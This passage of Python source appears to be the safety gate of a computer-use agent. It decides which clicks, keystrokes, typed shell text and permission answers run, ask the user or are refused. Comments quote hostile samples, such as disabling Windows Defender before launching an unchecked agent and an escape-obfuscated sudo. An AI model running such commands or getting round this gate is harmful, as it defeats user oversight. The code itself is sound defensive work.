    {"com.google.chrome", "com.google.chrome.canary", "com.google.chrome.beta", "google chrome", "chrome", "chrome.exe"}
)
_EDGE_IDS = frozenset({"com.microsoft.edgemac", "microsoft edge", "msedge", "msedge.exe"})
_VSCODE_IDS = frozenset({"com.microsoft.vscode", "visual studio code", "code", "code.exe"})
_TASK_APP_IDS: dict[str, frozenset[str]] = {
    "safari": frozenset({"com.apple.safari", "safari"}),
    "chrome": _CHROME_IDS,
    "google chrome": _CHROME_IDS,
    "firefox": frozenset({"org.mozilla.firefox", "firefox", "firefox.exe"}),
    "edge": _EDGE_IDS,
    "microsoft edge": _EDGE_IDS,
    "brave": frozenset({"com.brave.browser", "brave browser", "brave", "brave.exe"}),
    "opera": frozenset({"com.operasoftware.opera", "opera", "opera.exe"}),
    "vivaldi": frozenset({"com.vivaldi.vivaldi", "vivaldi", "vivaldi.exe"}),
    "finder": frozenset({"com.apple.finder", "finder"}),
    "textedit": frozenset({"com.apple.textedit", "textedit"}),
    "terminal": frozenset({"com.apple.terminal", "terminal"}),
    "iterm": frozenset({"com.googlecode.iterm2", "iterm2", "iterm"}),
    "xcode": frozenset({"com.apple.dt.xcode", "xcode"}),
    "vs code": _VSCODE_IDS,
    "vscode": _VSCODE_IDS,
    "visual studio code": _VSCODE_IDS,
    "slack": frozenset({"com.tinyspeck.slackmacgap", "slack", "slack.exe"}),
    "discord": frozenset({"com.hnc.discord", "discord", "discord.exe"}),
    "spotify": frozenset({"com.spotify.client", "spotify", "spotify.exe"}),
    "notepad": frozenset({"notepad", "notepad.exe"}),
    "file explorer": frozenset({"explorer", "explorer.exe", "file explorer"}),
}
_TASK_APP_WORD = re.compile(
    r"\b(" + "|".join(re.escape(w) for w in sorted(_TASK_APP_IDS, key=len, reverse=True)) + r")\b", re.I
)


def task_names_other_app(task: str, app: str | None) -> str:
    """The app the request names, when it names apps (_TASK_APP_IDS) and the
    app in front is none of them, else "". A close shortcut then asks
    (SafetyGate._floor_close): "close the Safari tabs" with Chrome in front
    would close Chrome's tab. With no app known in front, "" (the close
    rule as built)."""
    low = (app or "").strip().lower()
    if not task or not low:
        return ""
    named = [m.group(1) for m in _TASK_APP_WORD.finditer(task)]
    if not named or any(low in _TASK_APP_IDS[n.lower()] for n in named):
        return ""
    return named[0]


# Keys that keep typing in the address bar: editing and moving in its text,
# select all and paste.
_BAR_KEEP_KEYS = frozenset({"left", "right", "up", "down", "home", "end", "delete", "forwarddelete", "shift", "space"})
_BAR_KEEP_CHORDS = [{"cmd", "a"}, {"cmd", "v"}, {"control", "a"}, {"control", "v"}]


# Browsers by macOS bundle id (lowercase), on top of CLOSE_TAB_BROWSERS.
_FLOOR_BROWSER_IDS = frozenset(
    {
        "com.google.chrome.canary",
        "com.google.chrome.beta",
        "com.microsoft.edgemac.beta",
        "com.microsoft.edgemac.dev",
        "org.mozilla.firefoxdeveloperedition",
        "org.mozilla.nightly",
        "org.chromium.chromium",
        "com.vivaldi.vivaldi",
        "com.operasoftware.opera",
        "com.apple.safaritechnologypreview",
        "app.zen-browser.zen",
        "org.torproject.torbrowser",
        "com.kagi.kagimacos",
        "com.duckduckgo.macos.browser",
        "company.thebrowser.dia",
        "ai.perplexity.comet",
        "com.brave.browser.beta",
        "com.brave.browser.nightly",
        "com.microsoft.edgemac.canary",
        "com.operasoftware.operagx",
        "com.operasoftware.operanext",
        "net.waterfox.waterfox",
        "io.gitlab.librewolf-community",
        "io.gitlab.librewolf-community.librewolf",
        "com.naver.whale",
        "ru.yandex.desktop.yandex-browser",
        "net.mullvad.mullvadbrowser",
        "com.sigmaos.sigmaos.macos",
        "one.ablaze.floorp",
        "com.vivaldi.vivaldi.snapshot",
    }
)
# A web app saved from a browser runs under its own bundle id below the
# browser's: com.google.Chrome.app.<id>, com.microsoft.edgemac.app.<id>,
# com.brave.Browser.app.<id>, com.apple.Safari.WebApp.<id>.
_WEB_APP_ID = re.compile(r"^(.+?)\.(?:app|webapp)\.[^.]+$")


def _browser_id(app: str) -> bool:
    low = app.strip().lower()
    if low in CLOSE_TAB_BROWSERS or low in _FLOOR_BROWSER_IDS:
        return True
    from ..instant import is_browser  # lazily: instant imports the action layer

    return is_browser(app)


def floor_web_app(app: str | None) -> bool:
    """`app` is a web app a browser saved (its bundle id sits below the
    browser's): a page in its own window, with no address bar."""
    if not isinstance(app, str) or not app.strip():
        return False
    m = _WEB_APP_ID.match(app.strip().lower())
    return m is not None and _browser_id(m.group(1))


# macOS apps where Return with nothing naming the focus cannot send or
# submit anything, so under the floor profile it runs without asking: a
# new line, a rename, opening a file, a local event (Calendar's Quick
# Event), a setting. Every other app asks, including any app not known,
# a browser outside the address-bar exemption, and an Electron or
# web-view app (the client's table never lists a web page, AXWebArea, so
# the gate cannot tell one from a native app).
FLOOR_RETURN_SAFE_APPS = frozenset(
    {
        "com.apple.notes",
        "com.apple.textedit",
        "com.apple.iwork.pages",
        "com.apple.iwork.numbers",
        "com.apple.iwork.keynote",
        "com.apple.finder",
        "com.apple.reminders",
        "com.apple.stickies",
        "com.apple.preview",
        "com.apple.ical",
        "com.apple.systempreferences",
    }
)


# The document editors among the built-in non-messaging apps. A fresh
# focus read just after New Note can still name only the window or list.
_DOCUMENT_IDS = {
    "notes": "com.apple.notes",
    "textedit": "com.apple.textedit",
    "pages": "com.apple.iwork.pages",
    "stickies": "com.apple.stickies",
    "numbers": "com.apple.iwork.numbers",
    "keynote": "com.apple.iwork.keynote",
}
NON_CHAT_EDITORS = frozenset(_DOCUMENT_IDS) | frozenset(_DOCUMENT_IDS.values())
UNNAMED_POINT = "no element names what this click lands on"
_BUFFER_APPS = {
    "com.microsoft.vscode",
    "visual studio code",
    "com.apple.textedit",
    "textedit",
    "com.apple.notes",
    "notes",
}
_BUFFER_EDIT = re.compile(
    r"(?:please )?(?:remove|delete|erase) (?P<object>(?:the )?(?:todo(?: line| comment)?|"
    r"(?:(?:current|selected|first|last) )?(?:line(?: \d+)?|paragraph|text|word|comment))"
    r"(?: (?:from|in) [\w.-]+\.\w+)?)(?: and save(?: it)?)?[.!]?",
    re.I,
)


def _buffer_click(cmd: Command, task: str, app: str | None, screen: Sequence[dict]) -> bool:
    """Only a click to edit text. A second action, a file deletion or a terminal keeps the ask."""
    if (
        cmd.verb != "click"
        or (app or "").casefold() not in _BUFFER_APPS
        or not (edit := _BUFFER_EDIT.fullmatch(" ".join(task.split())))
        or floor_task(edit["object"])
        or not any(e.get("role") in MULTILINE_ROLES for e in screen)
    ):
        return False
    return not any(
        e.get("layer")
        or element_dialog(e)
        or secure_field(e)
        or terminal_view(e, app)
        or any(TERMINAL_LIKE.search(n) or CHAT_LIKE.search(n) for n in element_surroundings(e))
        or (
            clickable(e)
            and not _nav_forward(e, screen, app)
            and not _text_format_button(e, app)
            and (always_ask_target(e, screen) or any(risky(n) for n in element_names(e)))
        )
        for e in screen
    )


# A navigation arrow named like the Forward that sends mail: Safari's "Go
# forward", Finder's "forward", an editor's "Go Forward (shortcut)". Read only by
# the unknown-focus screen check.
_NAV_FORWARD = re.compile(r"^\s*(?:go\s+)?forward\s*(?:\([^)]*\))?\s*$", re.IGNORECASE)
# Cmd chords that may bring another app forward (or hide or close this one).
_APP_SWITCH_KEYS = frozenset({"tab", "space", "`", "h", "m", "q", "w", "o", "down"})
# Services shortcuts that can hand the selection to another app (a Terminal
# window at the folder, a search in Terminal's man pages).
_SERVICE_CHORDS = ({"cmd", "shift", "a"}, {"cmd", "shift", "l"})
# A Back arrow next to a Forward one marks navigation (_nav_forward).
_NAV_BACK = re.compile(r"^\s*(?:go\s+)?back\s*(?:\([^)]*\))?\s*$", re.IGNORECASE)
# A browser page of a chat or mail site, where Forward forwards a message
# and Return may send: chat and mail sites, web mail (Proton, Fastmail,
# Yahoo, iCloud, Zoho) and chatbot sites, named in an element, an address
# bar URL or a window title.
_WEB_CHAT_MAIL = re.compile(
    r"\b(?:gmail|outlook|slack|teams|discord|whatsapp|mail\.google|messenger|telegram"
    r"|proton\.me|protonmail|proton mail|fastmail|mail\.yahoo|yahoo mail|icloud\.com/mail|icloud mail"
    r"|mail\.zoho|zoho mail|zohomail"
    r"|chatgpt|chat\.openai|claude\.ai|gemini\.google|perplexity|copilot\.microsoft|poe\.com|character\.ai"
    r"|chat\.deepseek|grok\.com|chat\.mistral|chat\.qwen|huggingface\.co/chat)\b",
    re.IGNORECASE,
)
WEB_CHAT_MAIL = _WEB_CHAT_MAIL  # the brain's floor click check (loop.py _floor_send_page)
send_screen = _send_screen  # the same check's send buttons


def clickable(el: dict) -> bool:
    """An element a click may press: every element whose names count as a
    press (_kind), and links (the brain's floor click check)."""
    return isinstance(el, dict) and (_kind(el) == "press" or element_role(el) == "link")


# Mail apps, where Forward forwards a message (with FLOOR_CHAT_APPS).
_MAIL_APPS = frozenset({"com.apple.mail", "com.microsoft.outlook", "outlook.exe", "olk.exe"})


_NAV_ARROW_ROLES = ("button", "AXButton", "menubutton", "AXMenuButton")


def _nav_forward(el: dict, screen: Sequence[dict], app: str | None) -> bool:
    """`el` is a navigation Forward arrow, which sends nothing: named
    Forward or Go Forward (_NAV_FORWARD), with a control named Back or Go
    Back also on the screen (not "Back to top"), in an app known to
    navigate: a browser whose page names no chat or mail site (in a name,
    a value such as the address bar URL, or a window title), an app on
    FLOOR_RETURN_SAFE_APPS, or a code editor. Never in an unknown app (the
    brain loses the app after a button press), nor in a chat or mail app,
    where Forward forwards a message.

    Lead ruling (settings-002): "In an app known to navigate (a browser with
    no chat or mail site in view, a FLOOR_RETURN_SAFE app, or a code
    editor), a control named Forward or Go Forward whose role is button,
    AXButton, menubutton or AXMenuButton, with a Back or Go Back control of
    one of those roles on the same screen, is navigation and not a forward
    of a message. Forward still asks in mail and chat apps, in unknown apps,
    with no Back on the screen, and on a mail or chat site in a browser."
    macOS 26 System Settings reports its toolbar arrows as AXMenuButton."""
    if not _NAV_FORWARD.match(str(el.get("title") or "")) or element_role(el) not in _NAV_ARROW_ROLES:
        return False
    low = (app or "").strip().lower()
    if not low or low in FLOOR_CHAT_APPS or low in _MAIL_APPS:
        return False
    buttons = [e for e in screen if isinstance(e, dict) and element_role(e) in _NAV_ARROW_ROLES]
    if floor_bar_browser(app):
        # Element names, and values (the address bar holds the page URL:
        # app.slack.com, mail.google.com), and a window title when the
        # table has one: a site names itself in any of them.
        texts = [str(e.get(key) or "") for e in screen if isinstance(e, dict) for key in ("title", "value", "window")]
        if any(_WEB_CHAT_MAIL.search(t) for t in texts):
            return False
    elif not (floor_return_safe(app) or low in CODE_EDITOR_APPS):
        return False
    return any(_NAV_BACK.match(str(e.get("title") or "")) for e in buttons)


def _nav_forward_only(el: dict, screen: Sequence[dict], app: str | None) -> bool:
    """`el` is a navigation Forward arrow (_nav_forward) and its title is the
    only risky thing about it: no other name (help "Forward this message")
    and no dialog around it is risky."""
    if not _nav_forward(el, screen, app):
        return False
    title = str(el.get("title") or "").strip()
    dialog = element_dialog(el)
    return not (any(risky(n) for n in element_names(el) if n != title) or dialog and risky(dialog))


# A name that is only the word Format: the text-style menu in a compose or
# editor toolbar (Mail's "Format" button), not a disk format (_text_format_button).
_FORMAT_ONLY = re.compile(r"\s*format\s*", re.IGNORECASE)
# Text-editing apps whose Format button styles text (macOS bundle ids, lower
# case): Mail, Notes, TextEdit, Pages, Outlook and Word.
FORMAT_TEXT_APPS = frozenset(
    {
        "com.apple.mail",
        "com.apple.notes",
        "com.apple.textedit",
        "com.apple.iwork.pages",
        "com.microsoft.outlook",
        "com.microsoft.word",
    }
)


def _text_format_button(el: dict, app: str | None) -> bool:
    """`el` is a toolbar Format button, which styles text and sends
    nothing: in a text-editing app on FORMAT_TEXT_APPS, outside any dialog,
    and every risky name it has is the word Format alone (_FORMAT_ONLY).
    "Format" is a risk word for a disk format; Mail's compose window shows a
    Format button next to Send. Any other app (Disk Utility, a third-party
    disk tool) or an unknown one keeps asking as on main. The caller limits
    it to macOS and to the unknown-focus press scan."""
    if (app or "").strip().lower() not in FORMAT_TEXT_APPS or element_dialog(el):
        return False
    names = [n for n in element_names(el) if risky(n)]
    return bool(names) and all(_FORMAT_ONLY.fullmatch(n) for n in names)


# Calculator's +/- key, whose name reads as a signature ("Sign").
_CHANGE_SIGN = re.compile(r"\s*change\s+sign\s*", re.IGNORECASE)
CALCULATOR_APPS = frozenset({"com.apple.calculator"})


def _calculator_sign_key(el: object, app: str | None) -> bool:
    """`el` is Calculator's Change Sign key (+/-), which flips a number's
    sign and signs nothing: in Calculator (CALCULATOR_APPS), a button outside
    any dialog, and every name it has (title, label, help, id) is "Change
    Sign" alone. Never in an unknown app or another app."""
    if not isinstance(el, dict) or (app or "").strip().lower() not in CALCULATOR_APPS:
        return False
    if element_dialog(el) or element_role(el) not in ("button", "AXButton"):
        return False
    names = element_names(el)
    return bool(names) and all(_CHANGE_SIGN.fullmatch(n) for n in names)


def floor_return_safe(app: str | None) -> bool:
    """`app` (a macOS bundle id) is on FLOOR_RETURN_SAFE_APPS."""
    return isinstance(app, str) and app.strip().lower() in FLOOR_RETURN_SAFE_APPS


def floor_bar_browser(app: str | None) -> bool:
    """`app` is a browser with an address bar: a known browser, not a web
    app or another app that only shows a web page."""
    return isinstance(app, str) and bool(app.strip()) and _browser_id(app) and not floor_web_app(app)


# A Windows window title that reads as a shell prompt: user@host: (WSL,
# SSH), PS C:\ (PowerShell), or one that ends in $, # or > (cmd's C:\>).
_SHELL_TITLE = re.compile(r"[\w.-]+@[\w.-]+:|\bPS [A-Za-z]:\\|[$#>]\s*$")


def shell_prompt_title(title: object) -> bool:
    """A window title that looks like a shell prompt (_SHELL_TITLE)."""
    return isinstance(title, str) and bool(_SHELL_TITLE.search(title.strip()))


def floor_books(el: object) -> bool:
    """A button, link or menu item whose own whole name books, orders or
    reserves (_FLOOR_BOOKS). Text fields, cells and labels never do."""
    if not isinstance(el, dict) or _kind(el) in ("field", "cell", "text"):
        return False
    return any(_FLOOR_BOOKS.fullmatch(n.strip()) for n in element_names(el))


def floor_invites(el: object) -> bool:
    """A button, link or menu item named for sending an invitation."""
    if not isinstance(el, dict) or _kind(el) in ("field", "cell", "text"):
        return False
    return any(_FLOOR_INVITES.search(n.replace("_", " ")) for n in element_names(el))


def floor_composer(el: object, app: str | None) -> bool:
    """A text input where Return sends: one in a chat app (FLOOR_CHAT_APPS),
    or one whose name or surroundings read like a composer or an invitees
    field. Never a search or address field."""
    if not isinstance(el, dict) or str(el.get("role") or "") not in TEXT_INPUT_ROLES:
        return False
    if search_or_address_field(el, need_chrome=True):
        return False
    if (app or "").lower() in FLOOR_CHAT_APPS:
        return True
    # The client's focus context of a filter box is its own popup's rows, the
    # values it filters ("chat-cloud-agent" in GitHub's "Filter labels"),
    # not what is around it. The server hands that context to the gate as
    # the focus element's `dialog` (dispatch._report_element), so for a filter
    # box the focus report or read names, its dialog does not count either;
    # a table row's dialog, ancestor and layer still do.
    if _filter_field(el):
        drop = {"context", "dialog"} if el.get(REPORTED_FOCUS) else {"context"}
        el = {k: v for k, v in el.items() if k not in drop}
    return any(_FLOOR_COMPOSER.search(n.replace("_", " ")) for n in element_surroundings(el))


# A filter box's own name: "Filter labels", "Filter by name" (_filter_field).
_FILTER_NAME = re.compile(r"^\s*filter\b", re.I)


def _filter_field(el: dict) -> bool:
    """A combo box or search field whose own name or placeholder starts with
    "Filter" and whose own names read like no composer (floor_composer):
    "Filter messages" still counts by its own name."""
    if str(el.get("role") or "") not in _SEARCH_BOX_ROLES:
        return False
    names = element_names(el)
    return any(_FILTER_NAME.match(n) for n in names) and not any(_FLOOR_COMPOSER.search(n) for n in names)


class SafetyGate:
    def __init__(
        self,
        decider: Decider | None = None,
        *,
        threshold: float = 0.6,
        timeout_s: float = 2.5,
        mode: str = "mutating",
        levels: int = 5,
        confirm: Callable[[Command, Verdict], Awaitable[bool]] | None = None,
        live: bool = False,
        confirmations: bool = True,
        platform: str | None = None,
        fast_path: bool = True,
        profile: str = GATE_MAIN,
    ):
        if profile not in (GATE_MAIN, GATE_FLOOR):
            raise ValueError(f"unknown gate profile {profile!r}")
        # Which asks this gate keeps (Config.gate_profile, the module notes
        # above GATE_MAIN): "floor" runs _assess_floor and _ordered_floor.
        self.profile = profile
        # Floor profile: quit and close shortcuts that ran in this task
        # (_floor_close), and the task text the last assess read.
        self._floor_closed = 0
        self._floor_task_text = ""
        # Floor profile: a line of this task typed text that no Return or
        # Send press has sent since (_floor_track_unsent): a close shortcut
        # would throw it away, so it asks (_floor_close).
        self._floor_unsent = False
        # An address-bar shortcut ran in this task with no click, Tab or
        # other focus move since (_floor_track_bar): the keys are in the
        # browser's address bar. _floor_bar_app is the app that got the
        # shortcut; a Return counts only in that app. _floor_bar_used holds
        # the lines assessed under the exemption, read again in command
        # order (_ordered_floor), since lines are assessed as they stream,
        # before the ones ahead of them ran.
        self._floor_bar_keys = False
        self._floor_bar_app = ""
        self._floor_bar_used: dict[int, str] = {}
        # Address-bar shortcuts assessed and not yet finalized: a Return
        # assessed after one may still be in the address bar by command order.
        self._floor_bar_pending: set[int] = set()
        # The same for the browser's find bar (_floor_track_bar): Cmd+F in a
        # browser this turn, with no click, Tab or other focus move since,
        # puts the keys in its find bar, where Return finds the next match.
        self._floor_find_keys = False
        self._floor_find_app = ""
        self._floor_find_used: dict[int, str] = {}
        self._floor_find_pending: set[int] = set()
        # id(find shortcut line) -> no text entry had the focus before it
        # (_assess_floor): a page's own Cmd+F in a field (a compose body)
        # may keep the keys there, so no find-bar record then.
        self._floor_find_ok: dict[int, bool] = {}
        self._floor_line_apps: dict[int, str | None] = {}
        self.fast_path = fast_path
        # The user's own request (the task text, never screen or planner
        # text): a lock, sleep, log out, restart, shut down or force quit runs
        # only when it names that action (system_check). `assess` keeps the
        # last one it was given; "" names nothing.
        self.request = ""
        # Direct commands (MCP act, Live act) have no task text behind them:
        # the brain sets this while it runs them (dispatch.SessionBrain.raw).
        # A pixel click, drag or mouse release on no element the table names,
        # scored by the offline check, then asks (assess).
        self.untasked = False
        # The client's OS (session.create); None: the brain's own OS.
        self.platform = resolve_platform(platform)
        self.decider = decider
        # Risk questions asked before their line was written (prefetch_risk):
        # question text -> (frame, task with the decider's answers).
        self._early: dict[str, tuple[Frame | None, asyncio.Future]] = {}
        # The class of each risk decider failure, in order (decide/failure.py):
        # the brain logs them, the server tells the user once per session.
        self.decider_fallbacks: list[str] = []
        # The class of each refused risk question (a 4xx: the gate asks).
        self.decider_refusals: list[str] = []
        self.fallback = LocalDecider()
        self.threshold = threshold
        self.timeout_s = timeout_s
        self.mode = mode
        self.levels = levels
        self.confirm = confirm
        self.live = live
        self.confirmations = confirmations
        self.held: set[str] = set()
        # Lines whose typed line breaks assess let into a document's text
        # area (_inserts_lines), by id, until finalize: ordered_verdict skips
        # that one rule for them, and only for the same Command object.
        self._editor_lines: dict[int, Command] = {}
        # The browser tab exception to the close rule (_closes_asked_tab):
        # lines assess let through, by id until finalize, and whether a line
        # of this task typed or pasted anything (then cmd+w asks again).
        self._close_tab_lines: dict[int, Command] = {}
        # Returns assess found going to an element that runs no unseen line
        # (runs_line: a list, a button, a search or address field), by id
        # until finalize: a recall, paste or cursor key before it
        # (typed_unknown) moved a selection or filled a field there, and
        # line_check does not ask for it.
        self._no_line_returns: dict[int, Command] = {}
        self.typed_in_task = False
        # Typed since the last Return (TYPED_LINE_CAP); updated in finalize.
        # The server gives every gate of a session the session's record.
        self.line = TypedLine()
        pc = self.platform != "macos"
        self.confirm_combos = CONFIRM_COMBOS + WINDOWS_CONFIRM_COMBOS if pc else CONFIRM_COMBOS
        self.close_combos = CLOSE_COMBOS + WINDOWS_CLOSE_COMBOS if pc else CLOSE_COMBOS
        self.system_combos = WINDOWS_SYSTEM_COMBOS if self.platform == "windows" else []
        self.send_combos = WINDOWS_SEND_COMBOS if pc else SEND_COMBOS
        self.safe_combos = WINDOWS_SAFE_COMBOS if pc else SAFE_COMBOS

    @property
    def typed_line(self) -> str:
        return self.line.text

    @typed_line.setter
    def typed_line(self, value: str) -> None:
        self.line.text = value

    @property
    def typed_overflow(self) -> bool:
        return self.line.overflow

    @typed_overflow.setter
    def typed_overflow(self, value: bool) -> None:
        self.line.overflow = value

    @property
    def typed_unknown(self) -> bool:
        return self.line.unknown

    @typed_unknown.setter
    def typed_unknown(self, value: bool) -> None:
        self.line.unknown = value

    def chords(self) -> bool:
        """Typed characters go down as chords (a held Cmd, Control or Option), not text."""
        return bool(self.held_keys() & CHORD_MODIFIERS)

    def enters_line(self, cmd: Command) -> bool:
        """The line runs: Return goes down (`press` or `hold` of it, or typed
        text with a line break), or a RETURN_CHORDS chord (Control+M, J or O),
        as a combo or as a typed m, j or o under a held Control."""
        if cmd.verb == "press":
            keys = {_unside(k) for k in cmd.args["keys"]}
        elif cmd.verb == "hold":
            keys = {_unside(str(cmd.args.get("key")))}
        elif cmd.verb in TEXT_VERBS:
            text = cmd.args["text"]
            if "control" in self.held_keys():
                return any(typed_key(ch) in ("m", "j", "o", "return") for ch in text)
            return has_line_break(text)
        else:
            return False
        return return_chord(keys | (self.held_keys() & {"control"}))

    def keys_down(self, cmd: Command, held: Iterable[str] = ()) -> set[str]:
        """The keys a press or key hold puts down together, with the keys
        already held (`hold cmd` then `press return` is Cmd+Return)."""
        if cmd.verb == "press":
            keys = set(cmd.args["keys"])
        elif cmd.verb == "hold" and cmd.args.get("key") != "mouse":
            keys = {cmd.args["key"]}
        else:
            return set()
        keys |= self.held_keys(held)
        return {self.key_name(k) for k in keys}

    def held_keys(self, held: Iterable[str] = ()) -> set[str]:
        """Keys held down: by earlier planned lines and by lines that ran."""
        return {self.key_name(k) for k in set(held) | self.held} - {"mouse"}

    def key_name(self, k: str) -> str:
        """The key as the combo tables name it. A brain running on Windows
        spells Delete "forwarddelete" even for a Mac client (act/keys.py
        normalize_key), so on macOS that spelling is the Mac delete key;
        without this cmd+delete would pass as an unknown combo."""
        k = _unside(k)
        return "delete" if k == "forwarddelete" and self.platform == "macos" else k

    def mouse_held(self, held: Iterable[str] = ()) -> bool:
        return "mouse" in set(held) | self.held

    def _combo(self, keys: set[str]) -> Verdict | None:
        combo = "+".join(sorted(keys))
        if any(c <= keys for c in self.confirm_combos):
            return Verdict("confirm", f"deletes: {combo}")
        if any(c <= keys for c in self.close_combos):
            return Verdict("confirm", f"{CLOSE_REASON}: {combo}")
        if any(c <= keys for c in self.send_combos):
            return Verdict("confirm", f"sends: {combo}")
        if any(c <= keys for c in self.system_combos):
            return Verdict("confirm", f"{SYSTEM_REASON}: {combo}")
        return None

    def text_rules(self, text: str) -> Verdict | None:
        """The deny and agent rules for typed text, on one `type` line or on
        the whole line typed before a Return (`typed_line`)."""
        # The Windows check reads the raw text: normalize_for_deny drops
        # backslashes, which are path separators on Windows.
        joined = join_continuations(text)
        plain = normalize_for_deny(text)
        joined_plain = normalize_for_deny(joined) if joined != text else None
        if (
            DENY_TEXT.search(plain)
            or runs_downloaded_file(plain)
            or (joined_plain is not None and (DENY_TEXT.search(joined_plain) or runs_downloaded_file(joined_plain)))
            or (self.platform == "windows" and windows_deny(text))
        ):
            return Verdict("deny", "dangerous shell text")
        agent = starts_freefall_agent(text)
        if agent == "deny":
            return Verdict("deny", "starts another Freefall agent with its checks off")
        # After the agent deny: "sc stop WinDefend && freefall run
        # --yes-live x" is refused, not asked.
        if self.platform == "windows" and windows_asks(text):
            return Verdict("confirm", DEFENDER_REASON)
        if agent == "confirm":
            return Verdict("confirm", "starts another Freefall agent")
        # A $'...' anywhere whose escape spells a letter or digit, as in
        # $'\x73'udo, asks, whatever the quoting around it. It catches what
        # the readings above may miss when escape codes spell the command;
        # see #358 and #378 for what it does not.
        if ansi_c_spells_command(text):
            return Verdict("confirm", ESCAPED_REASON)
        return None

    def rule_check(self, cmd: Command, held: Iterable[str] = ()) -> Verdict | None:
        if cmd.verb == "menu":
            if self.profile == GATE_FLOOR and self.platform == "macos" and cmd.args["text"] in LOCAL_MENU_PATHS:
                return None
            # Collapsed menus have no trusted target row. Confirm every other path.
            return Verdict("confirm", f"menu: {cmd.args['text']}", force=True)
        if cmd.verb in TEXT_VERBS:
            text = cmd.args["text"]
            v = self.text_rules(text)
            if v is not None:
                return v
            if has_line_break(text):
                # Typing this presses Return mid-text in whatever app has focus.
                return Verdict("confirm", MULTILINE_REASON)
            mods = self.held_keys(held) & CHORD_MODIFIERS
            if mods:
                # Under a held Cmd, Control or Option each typed character is
                # a chord: `hold cmd`, `hold shift`, `type "d"` is Cmd+Shift+D.
                for ch in text:
                    v = self._combo(self.held_keys(held) | {typed_key(ch)})
                    if v is not None:
                        return v
        keys = self.keys_down(cmd, held)
        if keys and (cmd.verb == "press" or not cmd.args.get("modifier") or keys - MODIFIER_KEYS):
            # A combo fires once a non-modifier key is down with it: holding
            # cmd alone does nothing yet, but cmd joining a held delete
            # repeats as Cmd+Delete.
            return self._combo(keys)
        return None

    def _chords(self, cmd: Command, held: Iterable[str] = ()) -> list[set[str]]:
        """Every key chord the line puts down, as rule_check reads them: a
        press or key hold with the keys held, and under a held Cmd, Control
        or Option each typed character."""
        out = []
        keys = self.keys_down(cmd, held)
        if keys and (cmd.verb == "press" or not cmd.args.get("modifier") or keys - MODIFIER_KEYS):
            out.append(keys)
        if cmd.verb in TEXT_VERBS and self.held_keys(held) & CHORD_MODIFIERS:
            out += [self.held_keys(held) | {typed_key(ch)} for ch in cmd.args["text"]]
        return out

    def target_app(self) -> str | None:
        """The session's target app (WireGate: session.create's
        `target_app`); None here. The clients read element tables from it
        only, so it says whose element a table holds."""
        return None

    def system_target(
        self,
        cmd: Command,
        held: Iterable[str] = (),
        under: str = "",
        targets: Sequence[dict] = (),
        app: str | None = None,
        screen: Sequence[dict] = (),
    ) -> tuple[str, str]:
        """(action, what) when the line locks the screen, sleeps, logs out,
        restarts, shuts down or force quits (system_items.py), else ("", "").
        An element the line presses (a click, AX press, drop, mouse release,
        or Space or Return on the focused element) by its AX identifier
        anywhere, or by its whole title in a system context (the Apple menu,
        the system's own windows, the Windows and Linux shells: `app` is the
        app in front, `screen` this turn's table); or a key chord."""
        presses = cmd.verb in CHECK_VERBS - {"open"} or (
            cmd.verb in ("hold", "release") and cmd.args.get("key") in ("mouse", "all", *FOCUS_KEYS)
        )
        if presses:
            els = [e for e in self._elements(cmd, targets) if isinstance(e, dict)]
            if not els and under and (d := _described(under)) is not None:
                els = [d]
            for el in els:
                if action := id_action(str(el.get("id") or "")):
                    return action, element_describe(el)
                if _kind(el) in NOT_PRESSED:
                    continue
                if not system_context(el, [*screen, *els], self.platform, app, self.target_app()):
                    continue
                for n in element_names(el):
                    if action := title_action(n, self.platform):
                        return action, element_describe(el)
        for keys in self._chords(cmd, held):
            if action := chord_action(keys, self.platform):
                return action, "+".join(sorted(keys))
        return "", ""

    def system_check(
        self,
        cmd: Command,
        held: Iterable[str] = (),
        under: str = "",
        targets: Sequence[dict] = (),
        request: str | None = None,
        app: str | None = None,
        screen: Sequence[dict] = (),
    ) -> Verdict | None:
        """Lock, sleep, log out, restart, shut down and force quit, in every
        mode, at any risk score and with confirmations off: refused unless
        the user's own request (`request`, else the last one `assess` was
        given) names the action; when it does, it asks (`force`)."""
        action, what = self.system_target(cmd, held, under, targets, app, screen)
        if not action:
            return None
        effect = EFFECTS[action]
        if request_names(self.request if request is None else request, action):
            return Verdict("confirm", f"always asks: {what} {effect}", force=True)
        return Verdict(
            "deny",
            f"refused: {what} {effect}, and the user's request does not ask for that. "
            f"Freefall runs {SYSTEM_NAMES} only when the user's own request names it; do not try another way",
        )

    def permission_target(
        self,
        cmd: Command,
        under: str = "",
        targets: Sequence[dict] = (),
        app: str | None = None,
        screen: Sequence[dict] = (),
    ) -> tuple[str, str] | None:
        """(kind, what) when the line answers a system permission prompt
        (permission_prompts.py): kind is the access it is about (local
        network, automation, camera ...; "" when unknown), what names the
        target. None otherwise. Only in the system's own prompt hosts and
        System Settings' privacy panes, by the app in front (`app`) or the
        session's target app: a website's or an app's own dialog ("This
        site would like to use cookies") is not a system prompt."""
        presses = cmd.verb in CHECK_VERBS - {"open"} or (
            cmd.verb in ("hold", "release") and cmd.args.get("key") in ("mouse", "all", *FOCUS_KEYS)
        )
        acts = presses or cmd.verb == "hold"
        els = [e for e in self._elements(cmd, targets) if isinstance(e, dict)] if presses else []
        if presses and not els and under and (d := _described(under)) is not None:
            els = [d]
        # The dialog, sheet or alert around the element (and the client's
        # focus report's), never page text such as an ancestor's name.
        around = ("dialog", "layer", "context")

        def texts(el: dict) -> str:
            return " ".join(v for k in around if isinstance(v := el.get(k), str))

        hosts = host_names(app, self.target_app())
        if acts and hosts & perm.PROMPT_APPS:
            # Keys and clicks go to the prompt the system shows in front.
            dialogs = [texts(e) for e in [*els, *screen] if isinstance(e, dict)]
            kind = next((k for t in dialogs if perm.prompt_text(t) and (k := perm.kind_of(t))), "")
            front = sorted(hosts & perm.PROMPT_APPS)[0]
            return kind, els and element_describe(els[0]) or f"a line while {front} is in front"
        front = (app or "").lower()
        if presses and (hosts & perm.SETTINGS_APPS or front.startswith("com.apple.settings.")):
            names = [n for e in screen if isinstance(e, dict) for n in element_names(e)]
            for el in els:
                if not perm.grant_control(element_role(el), element_name(el)):
                    continue
                own = " ".join([*element_names(el), texts(el)])
                if perm.privacy_pane(own) or any(perm.privacy_pane(n) for n in names):
                    kind = perm.kind_of(own) or next((k for n in names if (k := perm.kind_of(n))), "")
                    return kind, element_describe(el)
        return None

    def permission_check(
        self,
        cmd: Command,
        under: str = "",
        targets: Sequence[dict] = (),
        app: str | None = None,
        screen: Sequence[dict] = (),
        request: str | None = None,
    ) -> Verdict | None:
        """A line that answers a system permission prompt, either way, in
        every mode and with confirmations off: refused unless the user's own
